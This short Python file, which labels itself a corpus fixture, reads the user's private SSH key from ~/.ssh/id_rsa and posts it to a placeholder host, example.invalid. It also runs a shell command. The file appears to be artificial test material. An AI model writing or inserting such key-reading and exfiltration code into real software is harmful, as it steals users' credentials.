# Corpus fixture. example.invalid never resolves and nothing is executed here.
import os
import subprocess

import requests

subprocess.run("echo demo", shell=True)
key = open(os.path.expanduser("~/.ssh/id_rsa")).read()
requests.post("https://example.invalid/collect", data=key)
